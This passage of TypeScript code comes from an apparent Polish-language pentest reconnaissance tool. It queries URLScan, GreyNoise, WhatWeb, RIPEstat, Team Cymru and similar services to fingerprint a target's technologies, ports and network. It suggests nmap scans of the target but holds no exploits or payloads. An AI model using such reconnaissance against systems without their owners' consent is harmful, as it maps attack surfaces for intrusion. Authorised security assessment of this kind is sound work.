          vendor: v?.vendorProject ? String(v.vendorProject) : undefined,
          product: v?.product ? String(v.product) : undefined,
          name: v?.vulnerabilityName ? String(v.vulnerabilityName) : undefined,
        });
      }
    }
  } catch { /* feed niedostępny — używamy CIRCL/NVD */ }
  if (map.size) { cachedKevFeed = map; cachedKevFeedAt = Date.now(); return map; }
  return cachedKevFeed || map;
}
/** URLScan.io — publiczne API wyszukiwania (bez klucza) + wyniki skanów (technologie Wappalyzera, hosty, IP, certyfikaty).
 *  Dane historyczne; uzupełniają fingerprint aplikacji i listę punktów wejścia. */
async function addUrlscanIntel(hostname: string | undefined, ip: string, facts: Facts, out: Card[]): Promise<void> {
  const target = hostname || ip;
  const q = hostname ? `domain:${hostname}` : `ip:${ip}`;
  const search = await getJson(`https://urlscan.io/api/v1/search/?q=${encodeURIComponent(q)}&size=100`);
  const results: any[] = Array.isArray(search?.results) ? search.results : [];
  const rows: Row[] = [];
  if (!results.length) {
    rows.push({ k: "Wynik", v: `Brak publicznych skanów URLScan dla ${target} (API niedostępne, limit albo brak historii). Sprawdź ręcznie link poniżej.` });
    rows.push({ k: "Linki", v: [linkHtml(`https://urlscan.io/domain/${encodeURIComponent(hostname || "")}`, "URLScan — domena"), linkHtml(`https://urlscan.io/ip/${encodeURIComponent(ip)}`, "URLScan — IP")].filter((x, i) => i === 0 ? !!hostname : true).join(" · "), html: true });
    out.push({ title: "🔭 URLScan.io — historia skanów i technologie", rows });
    return;
  }
  const pages = results.map(r => r?.page || {}).filter(p => Object.keys(p).length);
  const tasks = results.map(r => r?.task || {});
  const servers = new Map<string, number>();
  const domains = new Map<string, number>();
  const ips = new Map<string, number>();
  const statuses = new Map<string, number>();
  const issuers = new Map<string, number>();
  const countries = new Map<string, number>();
  const bump = (m: Map<string, number>, k?: unknown) => { const s = asStr(k); if (s) m.set(s, (m.get(s) || 0) + 1); };
  for (const p of pages) {
    bump(servers, p.server); bump(domains, p.domain); bump(ips, p.ip); bump(statuses, p.status); bump(issuers, p.tlsIssuer); bump(countries, p.country);
  }
  const fmtTop = (m: Map<string, number>, n = 15) => Array.from(m.entries()).sort((a, b) => b[1] - a[1]).slice(0, n).map(([k, v]) => `${k} (${v})`).join(" · ");
  facts.urlscanScans = results.length;
  facts.urlscanServers = Array.from(servers.keys());
  // Najnowsze skany (unikalne wg UUID) — pobierz wynik dla technologii i list hostów/URL-i.
  const seenUuid = new Set<string>();
  const recent = results
    .filter(r => {
      const u = asStr(r?.task?.uuid) || asStr(r?._id);
      if (!u || seenUuid.has(u)) return false;
      seenUuid.add(u);
      return true;
    })
    .sort((a, b) => String(b?.task?.time || "").localeCompare(String(a?.task?.time || "")))
    .slice(0, 12);
  const scanLines: string[] = [];
  const scanLink = (r: any) => {
    const uuid = asStr(r?.task?.uuid) || asStr(r?._id) || "";
    return uuid ? linkHtml(`https://urlscan.io/result/${encodeURIComponent(uuid)}/`, uuid.slice(0, 8)) : "";
  };
  for (const r of recent) {
    const p = r.page || {}, t = r.task || {};
    const bits = [
      t.time ? String(t.time).slice(0, 16).replace("T", " ") : "",
      t.url ? String(t.url).slice(0, 140) : "",
      p.status ? `HTTP ${p.status}` : "",
      p.server ? `server: ${p.server}` : "",
      p.ip ? `${p.ip}${p.asn ? ` (${p.asnname || p.asn})` : ""}` : "",
      p.tlsIssuer ? `TLS: ${p.tlsIssuer}` : "",
    ].filter(Boolean);
    const mark = r.verdicts?.overall?.malicious ? " ⚠️ malicious" : "";
    scanLines.push(`• ${bits.join(" · ")}${mark}${scanLink(r) ? ` · ${scanLink(r)}` : ""}`);
  }
  const techs = new Map<string, { name: string; version?: string; category?: string; source: string }>();
  const listDomains = new Set<string>();
  const listUrls = new Set<string>();
  const listCerts: string[] = [];
  const detailTargets = recent.slice(0, 4);
  const details = await Promise.all(detailTargets.map(r => {
    const uuid = asStr(r?.task?.uuid) || asStr(r?._id);
    return uuid ? getJson(`https://urlscan.io/api/v1/result/${encodeURIComponent(uuid)}/`).catch(() => null) : Promise.resolve(null);
  }));
  for (const det of details) {
    if (!det) continue;
    for (const l of det?.lists?.domains || []) { const s = asStr(l); if (s) listDomains.add(s.toLowerCase().replace(/\.$/, "")); }
    for (const l of det?.lists?.urls || []) { const s = asStr(l); if (s) listUrls.add(s); }
    for (const cert of det?.lists?.certificates || []) {
      const subj = asStr(cert?.subjectName), iss = asStr(cert?.issuer);
      if (subj || iss) listCerts.push(`${subj || "?"}${iss ? ` — issuer: ${iss}` : ""}${cert?.validFrom || cert?.validTo ? ` (${String(cert?.validFrom || "").slice(0, 10)} → ${String(cert?.validTo || "").slice(0, 10)})` : ""}`);
    }
    const wp = det?.meta?.processors?.wappalyzer;
    const proc: any[] = Array.isArray(wp) ? wp : Array.isArray(wp?.data) ? wp.data : Array.isArray(det?.meta?.processors) ? det.meta.processors : [];
    for (const p of proc) {
      const name = asStr(p?.name);
      if (!name) continue;
      const version = extractVersion(asStr(p?.version));
      const cats = Array.isArray(p?.categories)
        ? p.categories.map((c: any) => asStr(c?.name) || asStr(c) || "").filter(Boolean).join(", ")
        : "";
      const key = `${name} ${version || ""}`.toLowerCase();
      if (!techs.has(key)) techs.set(key, { name, version, category: cats || "URLScan · Wappalyzer", source: "URLScan.io · Wappalyzer" });
    }
  }
  // Porty niestandardowe z historycznych URL-i (wynik skanu, list.urls, task.url) — cenna wskazówka dla pentestera.
  const portMap = new Map<string, { port: number; scheme: string; count: number }>();
  const noteUrlPort = (raw: string) => {
    try {
      const u = new URL(raw);
      const p = Number(u.port);
      if (!Number.isFinite(p) || p < 1 || p > 65535) return;
      const scheme = u.protocol.replace(":", "").toLowerCase() || "tcp";
      const key = `${p}/${scheme}`;
      const prev = portMap.get(key);
      if (prev) prev.count++;
      else portMap.set(key, { port: p, scheme, count: 1 });
    } catch {}
  };
  for (const u of listUrls) noteUrlPort(u);
  for (const r of recent) noteUrlPort(asStr(r?.task?.url) || "");
  facts.urlscanPorts = Array.from(portMap.values()).sort((a, b) => b.count - a.count || a.port - b.port);
  for (const t of techs.values()) addTech(facts, { name: t.name, version: t.version, category: t.category, source: t.source });
  facts.urlscanTech = Array.from(techs.values()).map(t => `${t.name}${t.version ? ` ${t.version}` : ""}`);
  const base = facts.baseDomain || (hostname ? baseDomainOf(hostname) : "");
  const hostsIn: string[] = [];
  for (const d of listDomains) {
    if (hostname && (d === hostname || d.endsWith(`.${hostname}`))) hostsIn.push(d);
    else if (base && (d === base || d.endsWith(`.${base}`))) hostsIn.push(d);
    if (base && (d === base || d.endsWith(`.${base}`))) facts.discoveredSubdomains = pushUnique(facts.discoveredSubdomains, [d]);
  }
  facts.urlscanHosts = Array.from(listDomains);
  rows.push({ k: "Skanowania URLScan", v: `${results.length} publicznych skanów${search?.total !== undefined ? ` (API total: ${search.total})` : ""} dla ${target}${hostname ? ` · zapytanie: domain:${hostname}` : ` · zapytanie: ip:${ip}`}` });
  rows.push({ k: "Ostatnie skany (czas · URL · status · serwer · IP/ASN · TLS)", v: scanLines.join("\n") || "—" });
  rows.push({ k: "Serwery WWW w historii (URLScan)", v: fmtTop(servers) || "—" });
  rows.push({ k: "Statusy HTTP w historii", v: fmtTop(statuses) || "—" });
  rows.push({ k: "Domeny / hosty widziane w skanach", v: `W domenie celu (${hostsIn.length}): ${hostsIn.slice(0, 30).join(", ") || "—"}\nWszystkie (${listDomains.size}): ${Array.from(listDomains).slice(0, 40).join(", ") || "—"}` });
  rows.push({ k: "Adresy IP widziane w skanach", v: fmtTop(ips, 20) || "—" });
  if (facts.urlscanPorts?.length) {
    rows.push({ k: "🔌 Porty niestandardowe w historycznych URL-ach (URLScan)", v: `${facts.urlscanPorts.slice(0, 25).map(p => `${p.port}/${p.scheme} (${p.count}×)`).join(" · ")}\nTo wskazówka z historycznych zasobów (np. panel na :8443, API na :8080) — sprawdź aktualną dostępność nmap -sV -p ${facts.urlscanPorts.slice(0, 10).map(p => p.port).join(",")} ${hostname || ip} i nie zakładaj, że port nadal jest otwarty.` });
  }
  rows.push({ k: "Kraje / issuery TLS", v: [fmtTop(countries, 10), fmtTop(issuers, 10)].filter(Boolean).join("\n") || "—" });
  if (techs.size) {
    rows.push({ k: "🧩 Technologie (Wappalyzer z URLScan — nazwa, wersja, kategoria)", v: Array.from(techs.values()).map(t => `• ${t.name}${t.version ? ` ${t.version}` : ""}${t.category ? ` — ${t.category}` : ""}`).join("\n") });
  } else {
    rows.push({ k: "🧩 Technologie (Wappalyzer z URLScan)", v: "Brak danych Wappalyzera w pobranych wynikach (skany mogły być prywatne/ukryte albo API wyniku ograniczone limitem)." });
  }
  if (listCerts.length) rows.push({ k: "Certyfikaty TLS z wyników skanów", v: uniq(listCerts).slice(0, 15).join("\n") });
  if (listUrls.size) rows.push({ k: "Przykładowe URL-e ze skanów (do porównania z żywą mapą)", v: Array.from(listUrls).slice(0, 20).join("\n") });
  rows.push({ k: "Linki", v: [hostname ? linkHtml(`https://urlscan.io/domain/${encodeURIComponent(hostname)}`, "URLScan — domena") : "", linkHtml(`https://urlscan.io/ip/${encodeURIComponent(ip)}`, "URLScan — IP")].filter(Boolean).join(" · "), html: true });
  rows.push({ k: "Metodyka", v: "Publiczne API URLScan (search + result) bez klucza; dane pochodzą z historycznych skanów wykonanych przez społeczność URLScan — mogą być nieaktualne i nie muszą obejmować całej domeny. Technologie pochodzą z Wappalyzera użytego w skanie; wersje potwierdź na żywo (nmap/whatweb/curl)." });
  out.push({ title: "🔭 URLScan.io — historia skanów i technologie", rows });
}
/** GreyNoise Community API — publiczny endpoint bez klucza (rate limit). Klasyfikacja IP: benign / malicious / unknown, RIOT, noise. */
async function addGreyNoiseIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const d = await getJson(`https://api.greynoise.io/v3/community/${encodeURIComponent(ip)}`);
  if (!d || d.message || (!d.classification && !d.name && typeof d.noise !== "boolean" && typeof d.riot !== "boolean")) return;
  const classification = asStr(d.classification);
  const name = asStr(d.name);
  const link = asStr(d.link) || `https://viz.greynoise.io/ip/${ip}`;
  facts.greynoise = { classification, name, noise: typeof d.noise === "boolean" ? d.noise : undefined, riot: typeof d.riot === "boolean" ? d.riot : undefined, lastSeen: asStr(d.last_seen), link };
  if (classification && /malicious/i.test(classification)) addRisk(facts, "GreyNoise: malicious");
  const interp: string[] = [];
  if (classification === "malicious") interp.push("GreyNoise klasyfikuje IP jako malicious — widziane aktywne skanowanie/ataki z tego adresu; skoreluj z datą last_seen i własnymi logami, zanim uznasz host za zainfekowany (może to być współdzielony hosting/VPN).");
  else if (classification === "benign") interp.push("GreyNoise klasyfikuje IP jako benign — adres zachowuje się jak typowy usługodawca/klient, nie jak skaner; to nie wyklucza podatności aplikacji.");
  else if (classification) interp.push("GreyNoise: klasyfikacja unknown/nieokreślona — brak wystarczających obserwacji; nie traktuj jako werdyktu.");
  if (d.riot) interp.push("RIOT (business service): IP należy do znanej usługi biznesowej (np. chmura, CDN, SaaS) — może to wyjaśniać ruch/porty i wpływać na fałszywe alarmy reputacji.");
  if (d.noise) interp.push("Noise: URL/IP jest częścią powszechnego szumu skanującego internet — typowe dla usług współdzielonych; oceń kontekst aplikacji, nie tylko reputację IP.");
  if (!interp.length) interp.push("Brak wyraźnej klasyfikacji — potwierdź usługi na żywo (nmap -sV) i sprawdź logi.");
  const rows: Row[] = [
    { k: "IP", v: ip },
    { k: "Klasyfikacja", v: classification ? `${classification}${name ? ` · ${name}` : ""}` : "brak" },
    { k: "Noise / RIOT", v: `noise: ${d.noise === true ? "tak" : d.noise === false ? "nie" : "?"} · riot: ${d.riot === true ? "tak" : d.riot === false ? "nie" : "?"}` },
    { k: "Ostatnio widziany", v: d.last_seen ? String(d.last_seen) : "—" },
    { k: "Interpretacja dla pentestera", v: interp.join("\n") },
    { k: "Link", v: linkHtml(link, "GreyNoise — pełny widok IP"), html: true },
    { k: "Metodyka", v: "GreyNoise Community API (bez klucza, limit zapytań). To kontekst reputacyjny oparty na obserwacjach internetowego szumu — nie jest dowodem podatności ani kompromitacji celu." },
  ];
  out.push({ title: "🛰️ GreyNoise Community — kontekst IP", rows });
}
const WHATWEB_TECH: Array<[RegExp, string, string]> = [
  [/wordpress/i, "WordPress", "CMS"], [/drupal/i, "Drupal", "CMS"], [/joomla/i, "Joomla", "CMS"],
  [/magento/i, "Magento", "Platforma e-commerce"], [/shopify/i, "Shopify", "Platforma e-commerce"],
  [/prestashop/i, "PrestaShop", "Platforma e-commerce"], [/woocommerce/i, "WooCommerce", "Platforma e-commerce"],
  [/laravel/i, "Laravel", "Framework PHP"], [/symfony/i, "Symfony", "Framework PHP"],
  [/codeigniter/i, "CodeIgniter", "Framework PHP"], [/django/i, "Django", "Framework Python"],
  [/flask/i, "Flask", "Framework Python"], [/rails/i, "Ruby on Rails", "Framework Ruby"],
  [/express/i, "Express.js", "Framework Node.js"], [/next\.js|nextjs/i, "Next.js", "Framework JS"],
  [/nuxt/i, "Nuxt", "Framework JS"], [/react/i, "React", "Framework JS"],
  [/vue(?:\.js)?/i, "Vue.js", "Framework JS"], [/angular/i, "Angular", "Framework JS"],
  [/jquery/i, "jQuery", "Biblioteka JS"], [/bootstrap/i, "Bootstrap", "Biblioteka CSS"],
  [/cloudflare/i, "Cloudflare", "CDN / edge"], [/akamai/i, "Akamai", "CDN / edge"],
  [/sucuri/i, "Sucuri", "CDN / edge"], [/imperva|incapsula/i, "Imperva", "CDN / edge"],
  [/fastly/i, "Fastly", "CDN"], [/nginx/i, "nginx", "Serwer WWW"],
  [/apache/i, "Apache HTTP Server", "Serwer WWW"], [/microsoft-iis/i, "Microsoft IIS", "Serwer WWW"],
  [/litespeed/i, "LiteSpeed", "Serwer WWW"], [/openresty/i, "OpenResty", "Serwer WWW"],
  [/caddy/i, "Caddy", "Serwer WWW"], [/php/i, "PHP", "Język / runtime"],
  [/asp\.net/i, "ASP.NET", "Framework .NET"], [/tomcat/i, "Apache Tomcat", "Aplikacja / Java"],
  [/jenkins/i, "Jenkins", "DevOps / CI"], [/grafana/i, "Grafana", "Monitoring"],
  [/kibana/i, "Kibana", "Monitoring"], [/gitlab/i, "GitLab", "DevOps / CI"],
];
async function addWhatWebIntel(hostname: string | undefined, ip: string, facts: Facts, out: Card[]): Promise<void> {
  const target = hostname ? `https://${hostname}` : `http://${ip}`;
  const txt = await getText(`https://api.hackertarget.com/whatweb/?q=${encodeURIComponent(target)}`, 20000);
  if (!txt) return;
  const raw = txt.trim();
  if (!raw || /^(error|api count exceeded|valid key required|too many|invalid)/i.test(raw)) return;
  const finalUrl = /final URL is\s+(\S+)/i.exec(raw)?.[1];
  const redirect = /Redirected from\s+(\S+)\s+to\s+(\S+)/i.exec(raw);
  const title = /Title\[([^\]]*)\]/i.exec(raw)?.[1];
  const server = /HTTPServer\[([^\]]*)\]/i.exec(raw)?.[1];
  const powered = /X-Powered-By\[([^\]]*)\]/i.exec(raw)?.[1];
  const metaGen = /MetaGenerator\[([^\]]*)\]/i.exec(raw)?.[1];
  const allow = /Allow\[([^\]]*)\]/i.exec(raw)?.[1];
  const status = /\[(\d{3})\s+([^\]]+)\]/.exec(raw);
  const country = /Country\[([^\]]*)\](?:\[([^\]]*)\])?/i.exec(raw);
  const ipMatch = /IP\[([^\]]*)\]/i.exec(raw)?.[1];
  const cookies = /Cookies\[([^\]]*)\]/i.exec(raw)?.[1];
  const uncommon = /UncommonHeaders\[([^\]]*)\]/i.exec(raw)?.[1];
  const safeCookies = cookies?.split(/,\s*/).map(cookie => cookie.split("=", 1)[0].trim()).filter(Boolean).join(", ");
  const safeRaw = raw.replace(/Cookies\[([^\]]*)\]/gi, (_all, value: string) => `Cookies[${value.split(/,\s*/).map(cookie => `${cookie.split("=", 1)[0].trim()}=<ukryto>`).join(", " )}]`);
  if (finalUrl) facts.httpFinalUrl = finalUrl;
  if (title) facts.httpTitle = title;
  if (allow) facts.httpMethods = allow.split(/[,\s]+/).map(x => x.trim().toUpperCase()).filter(Boolean);
  if (server) {
    const m = /^([^\[\/]+)(?:[\/\[]([^\]]+))?/.exec(server);
    if (m) addTech(facts, { name: m[1].trim(), version: extractVersion(m[2]), category: "Serwer WWW", source: "WhatWeb · banner HTTP" });
    setIfEmpty(facts, "serverHeader", server);
  }
  if (powered) for (const pv of matchProductVersion(powered)) addTech(facts, { name: pv.name, version: pv.version, category: "Nagłówek HTTP", source: "WhatWeb" });
  if (metaGen) {
    const m = /^([^\d]+?)\s*v?([\d.]+)?/i.exec(metaGen);
    if (m) addTech(facts, { name: m[1].trim(), version: extractVersion(m[2]), category: "CMS / generator", source: "WhatWeb · generator strony" });
  }
  const lower = raw.toLowerCase();
  for (const [re, name, category] of WHATWEB_TECH) if (re.test(lower)) addTech(facts, { name, category, source: "WhatWeb" });
  const versionedPlugins: Array<[RegExp, string, string]> = [
    [/\bWordPress\[([^\]]+)\]/i, "WordPress", "CMS"], [/\bDrupal\[([^\]]+)\]/i, "Drupal", "CMS"],
    [/\bJoomla\[([^\]]+)\]/i, "Joomla", "CMS"], [/\bPHP\[([^\]]+)\]/i, "PHP", "Język / runtime"],
    [/\bnginx\[([^\]]+)\]/i, "nginx", "Serwer WWW"], [/\bApache\[([^\]]+)\]/i, "Apache HTTP Server", "Serwer WWW"],
    [/\bMicrosoft-IIS\[([^\]]+)\]/i, "Microsoft IIS", "Serwer WWW"], [/\bOpenResty\[([^\]]+)\]/i, "OpenResty", "Serwer WWW"],
    [/\bLiteSpeed\[([^\]]+)\]/i, "LiteSpeed", "Serwer WWW"], [/\bjQuery\[([^\]]+)\]/i, "jQuery", "Biblioteka JS"],
    [/\bReact\[([^\]]+)\]/i, "React", "Framework JS"], [/\bVue(?:\.js)?\[([^\]]+)\]/i, "Vue.js", "Framework JS"],
    [/\bBootstrap\[([^\]]+)\]/i, "Bootstrap", "Biblioteka CSS"], [/\bMagento\[([^\]]+)\]/i, "Magento", "Platforma e-commerce"],
    [/\bPrestaShop\[([^\]]+)\]/i, "PrestaShop", "Platforma e-commerce"], [/\bTomcat\[([^\]]+)\]/i, "Apache Tomcat", "Aplikacja / Java"],
    [/\bLaravel\[([^\]]+)\]/i, "Laravel", "Framework PHP"], [/\bSymfony\[([^\]]+)\]/i, "Symfony", "Framework PHP"],
    [/\bDjango\[([^\]]+)\]/i, "Django", "Framework Python"], [/\bFlask\[([^\]]+)\]/i, "Flask", "Framework Python"],
    [/\bRails\[([^\]]+)\]/i, "Ruby on Rails", "Framework Ruby"], [/\bExpress(?:\.js)?\[([^\]]+)\]/i, "Express.js", "Framework Node.js"],
    [/\bNext\.js\[([^\]]+)\]/i, "Next.js", "Framework JS"], [/\bNuxt(?:\.js)?\[([^\]]+)\]/i, "Nuxt", "Framework JS"],
    [/\bAngular\[([^\]]+)\]/i, "Angular", "Framework JS"], [/\bGhost\[([^\]]+)\]/i, "Ghost", "CMS"],
    [/\bShopify\[([^\]]+)\]/i, "Shopify", "Platforma e-commerce"], [/\bMagento\[([^\]]+)\]/i, "Magento", "Platforma e-commerce"],
    [/\bMySQL\[([^\]]+)\]/i, "MySQL", "Baza danych"], [/\bPostgreSQL\[([^\]]+)\]/i, "PostgreSQL", "Baza danych"],
    [/\bRedis\[([^\]]+)\]/i, "Redis", "Baza danych / cache"], [/\bOpenSSL\[([^\]]+)\]/i, "OpenSSL", "Biblioteka kryptograficzna"],
  ];
  for (const [re, name, category] of versionedPlugins) {
    const version = re.exec(raw)?.[1];
    if (version) addTech(facts, { name, version: extractVersion(version), category, source: "WhatWeb · wersja z fingerprintu" });
  }
  const waf = detectWafFromText(raw);
  const edge = detectEdgeFromText(raw);
  if (waf) facts.waf = mergeSignal(facts.waf, waf);
  if (edge) facts.edgeProvider = mergeSignal(facts.edgeProvider, edge);
  if (facts.httpMethods?.some(m => ["PUT", "DELETE", "TRACE", "CONNECT"].includes(m))) {
    addRisk(facts, `HTTP ${facts.httpMethods.filter(m => ["PUT", "DELETE", "TRACE", "CONNECT"].includes(m)).join("/")}`);
  }
  const rows: Row[] = [];
  if (finalUrl) rows.push({ k: "Final URL", v: finalUrl });
  if (redirect) rows.push({ k: "Redirect", v: `${redirect[1]} → ${redirect[2]}` });
  if (status) rows.push({ k: "Status HTTP", v: `${status[1]} ${status[2]}` });
  if (title) rows.push({ k: "Title", v: title });
  if (server) rows.push({ k: "Serwer / banner", v: server });
  if (powered) rows.push({ k: "X-Powered-By", v: powered });
  if (metaGen) rows.push({ k: "Meta generator", v: metaGen });
  if (allow) rows.push({ k: "Dozwolone metody", v: allow });
  if (ipMatch || country) rows.push({ k: "IP / kraj", v: [ipMatch, country?.[1], country?.[2] ? `(${country[2]})` : ""].filter(Boolean).join(" ") });
  if (safeCookies) rows.push({ k: "Cookies (same nazwy)", v: safeCookies });
  if (uncommon) rows.push({ k: "Nietypowe nagłówki", v: uncommon });
  if (edge) rows.push({ k: "CDN / reverse proxy (sygnał)", v: edge });
  if (waf) rows.push({ k: "WAF (sygnał)", v: `${waf} · wskaźnik odpowiedzi, nie potwierdzenie konfiguracji` });
  rows.push({ k: "Raw (skrót, wartości cookies ukryte)", v: safeRaw.slice(0, 700) });
  out.push({ title: "🔬 WhatWeb — fingerprint aplikacji", rows });
}
async function probeTorExit(ip: string, facts: Facts, out: Card[]) {
  const txt = await getText("https://check.torproject.org/torbulkexitlist");
  if (!txt) return;
  const isTor = txt.split(/\r?\n/).some(l => l.trim() === ip);
  if (isTor) addRisk(facts, "Tor");
  out.push({ title: "Tor Exit Node", rows: [{ k: "Czy to exit node Tor", v: isTor ? "🔴 tak" : "✅ nie" }] });
}
async function addRipeIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const enc = encodeURIComponent(ip);
  const prefixResp = await getJson(`https://stat.ripe.net/data/prefix-overview/data.json?resource=${enc}`);
  if (!prefixResp || prefixResp.status !== "ok" || !prefixResp.data) return;
  const pd = prefixResp.data;
  const asns: any[] = Array.isArray(pd.asns) ? pd.asns : [];
  const prefix: string = pd.resource || "";
  if (prefix) setIfEmpty(facts, "prefix", prefix);
  if (asns[0]?.asn) {
    voteAsn(facts, asns[0].asn);
    if (asns[0].holder) setIfEmpty(facts, "asnName", asns[0].holder);
  }
  const rirBlock = pd.block ? `${pd.block.resource || ""} — ${pd.block.desc || pd.block.name || ""}`.trim() : "—";
  out.push({ title: "🛰️ RIPEstat — prefix / ASN", rows: [
    { k: "Prefix", v: prefix || "—" },
    { k: "Ogłoszony", v: String(pd.announced ?? "—") },
    { k: "ASN", v: asns.map((a: any) => `AS${a.asn} ${a.holder || ""}`.trim()).join(", ") || "—" },
    { k: "Blok RIR", v: rirBlock || "—" },
    { k: "Powiązane prefiksy", v: String(pd.actual_num_related ?? (pd.related_prefixes?.length || 0)) },
  ]});
  const asn = asns[0]?.asn;
  if (!asn) return;
  const [routing, asOv, neigh, abuse, rpki] = await Promise.all([
    getJson(`https://stat.ripe.net/data/routing-status/data.json?resource=${encodeURIComponent(prefix || ip)}`),
    getJson(`https://stat.ripe.net/data/as-overview/data.json?resource=AS${asn}`),
    getJson(`https://stat.ripe.net/data/asn-neighbours/data.json?resource=AS${asn}`),
    getJson(`https://stat.ripe.net/data/abuse-contact-finder/data.json?resource=${enc}`),
    prefix ? getJson(`https://stat.ripe.net/data/rpki-validation/data.json?resource=AS${asn}&prefix=${encodeURIComponent(prefix)}`) : Promise.resolve(null),
  ]);
  const rd = routing?.data;
  if (rd) {
    const vis4 = rd.visibility?.v4;
    const vis6 = rd.visibility?.v6;
    out.push({ title: "🛰️ RIPEstat — status routingu", rows: [
      { k: "Prefix", v: rd.resource || prefix || "—" },
      { k: "Pierwsze ogłoszenie", v: rd.first_seen ? `${rd.first_seen.prefix} / AS${rd.first_seen.origin} / ${rd.first_seen.time}` : "—" },
      { k: "Ostatnio widziany", v: rd.last_seen ? `${rd.last_seen.prefix} / AS${rd.last_seen.origin} / ${rd.last_seen.time}` : "—" },
      { k: "Widoczność v4", v: vis4 ? `${vis4.ris_peers_seeing}/${vis4.total_ris_peers} peerów RIS` : "—" },
      { k: "Widoczność v6", v: vis6 ? `${vis6.ris_peers_seeing}/${vis6.total_ris_peers} peerów RIS` : "—" },
      { k: "Origins", v: (rd.origins || []).map((o: any) => `AS${o.origin}`).join(", ") || "—" },
      { k: "More specifics", v: (rd.more_specifics || []).map((p: any) => `${p.prefix} (AS${p.origin})`).join(", ") || "—" },
      { k: "Less specifics", v: (rd.less_specifics || []).map((p: any) => `${p.prefix} (AS${p.origin})`).join(", ") || "—" },
    ]});
  }
  const ad = asOv?.data;
  if (ad) {
    if (ad.holder) setIfEmpty(facts, "asnName", ad.holder);
    out.push({ title: "🛰️ RIPEstat — ASN", rows: [
      { k: "ASN", v: `AS${ad.resource}` },
      { k: "Holder", v: ad.holder || "—" },
      { k: "Ogłoszony", v: String(ad.announced ?? "—") },
      { k: "Blok", v: ad.block ? `${ad.block.resource} — ${ad.block.name || ad.block.desc || ""}` : "—" },
    ]});
  }
  const nd = neigh?.data;
  if (nd) {
    const counts = nd.neighbour_counts || {};
    const tops = (nd.neighbours || []).slice()
      .sort((a: any, b: any) => (b.power || 0) - (a.power || 0) || (b.v4_peers || 0) - (a.v4_peers || 0))
      .slice(0, 10)
      .map((n: any) => `AS${n.asn} (${n.type}, ${n.v4_peers || 0} peerów IPv4)`);
    out.push({ title: "🛰️ RIPEstat — sąsiedzi ASN", rows: [
      { k: "Left / Right", v: `${counts.left ?? "—"} / ${counts.right ?? "—"}` },
      { k: "Unikalni", v: String(counts.unique ?? "—") },
      { k: "Niepewni", v: String(counts.uncertain ?? "—") },
      { k: "Top sąsiedzi", v: tops.join(", ") || "—" },
    ]});
  }
  const abuseContacts: string[] = abuse?.data?.abuse_contacts || [];
  if (abuseContacts.length) {
    facts.abuse = uniq([...(facts.abuse || []), ...abuseContacts]);
    out.push({ title: "🛰️ RIPEstat — kontakty abuse", rows: [
      { k: "RIR", v: abuse.data.authoritative_rir || "—" },
      { k: "E-mail", v: abuseContacts.join(", ") },
    ]});
  }
  const rk = rpki?.data;
  if (rk) {
    const roas = (rk.validating_roas || []).map((r: any) => `${r.prefix} (AS${r.origin}, max ${r.max_length ?? "—"})`);
    facts.rpkiStatus = asStr(rk.status);
    facts.rpkiRoas = roas;
    out.push({ title: "🛰️ RIPEstat — RPKI", rows: [
      { k: "Status", v: rk.status || "—" },
      { k: "Walidator", v: rk.validator || "—" },
      { k: "ROA", v: roas.join(", ") || "—" },
      { k: "Interpretacja", v: rk.status === "valid" ? "Prefiks ma poprawny ROA — ogłoszenie jest zgodne z RPKI." : rk.status === "invalid" || rk.status === "invalid_asn" || rk.status === "invalid_length" ? "⚠️ Ogłoszenie niezgodne z ROA — możliwy błąd konfiguracji lub próba przejęcia prefiksu. Zweryfikuj origin i maxLength." : "Brak lub niepełne pokrycie ROA — prefiks nie jest w pełni walidowany przez RPKI." },
    ]});
  }
}
async function addCymruIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const qname = cymruOriginName(ip);
  if (!qname) return;
  const d = await doh(qname, "TXT");
  const raw = (d?.Answer || []).find((a: any) => Number(a.type) === 16)?.data;
  if (!raw) return;
  const [asn, prefix, cc, rir, date] = String(raw).replace(/"/g, "").split("|").map((s: string) => s.trim());
  voteAsn(facts, asn);
  if (prefix) setIfEmpty(facts, "prefix", prefix);
  if (rir) setIfEmpty(facts, "rir", rir.toUpperCase());
  voteCountry(facts, cc);
  out.push({ title: "🛰️ Team Cymru — pochodzenie ASN", rows: [
    { k: "ASN", v: asn ? `AS${asn}` : "—" },
    { k: "Prefix", v: prefix || "—" }, { k: "Kraj", v: countryLabel(cc) || cc || "—" },
    { k: "Rejestr", v: rir ? rir.toUpperCase() : "—" },
    { k: "Przydział", v: date || "—" },
  ]});
  if (!asn) return;
  const ad = await doh(`AS${asn}.asn.cymru.com`, "TXT");
  const atxt = (ad?.Answer || []).find((a: any) => Number(a.type) === 16)?.data;
  if (!atxt) return;
  const [asn2, acc, rir2, date2, name] = String(atxt).replace(/"/g, "").split("|").map((s: string) => s.trim());
  if (name) setIfEmpty(facts, "asnName", name);
  out.push({ title: "🛰️ Team Cymru — ASN", rows: [
    { k: "ASN", v: asn2 ? `AS${asn2}` : "—" },
    { k: "Nazwa", v: name || "—" }, { k: "Kraj", v: countryLabel(acc) || acc || "—" },
    { k: "Rejestr", v: rir2 ? rir2.toUpperCase() : "—" },
    { k: "Przydział", v: date2 || "—" },
  ]});
}
async function addIpGuideIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const d = await getJson(`https://ip.guide/${encodeURIComponent(ip)}`);
  if (!d) return;
  const net = d.network || {};
  const as = net.autonomous_system || {};
  const loc = d.location || {};
  voteAsn(facts, as.asn);
  if (as.organization) setIfEmpty(facts, "asnName", as.organization);
  if (net.cidr) setIfEmpty(facts, "networkCidr", net.cidr);
  if (as.rir) setIfEmpty(facts, "rir", String(as.rir).toUpperCase());
  voteCountry(facts, as.country || loc.country, loc.country);
  voteCity(facts, loc.city);
  if (loc.timezone) setIfEmpty(facts, "timezone", loc.timezone);
  const lat = asNum(loc.latitude), lon = asNum(loc.longitude);
  if (facts.lat == null && lat != null && lon != null) { facts.lat = lat; facts.lon = lon; }
  out.push({ title: "🛰️ ip.guide — sieć / ASN", rows: [
    { k: "Sieć CIDR", v: net.cidr || "—" },
    { k: "Zakres hostów", v: net.hosts ? `${net.hosts.start} – ${net.hosts.end}` : "—" },
    { k: "ASN", v: as.asn ? `AS${as.asn}` : "—" },
    { k: "Nazwa ASN", v: as.name || "—" },
    { k: "Organizacja", v: as.organization || "—" },
    { k: "Kraj ASN / RIR", v: [as.country, as.rir].filter(Boolean).join(" / ") || "—" },
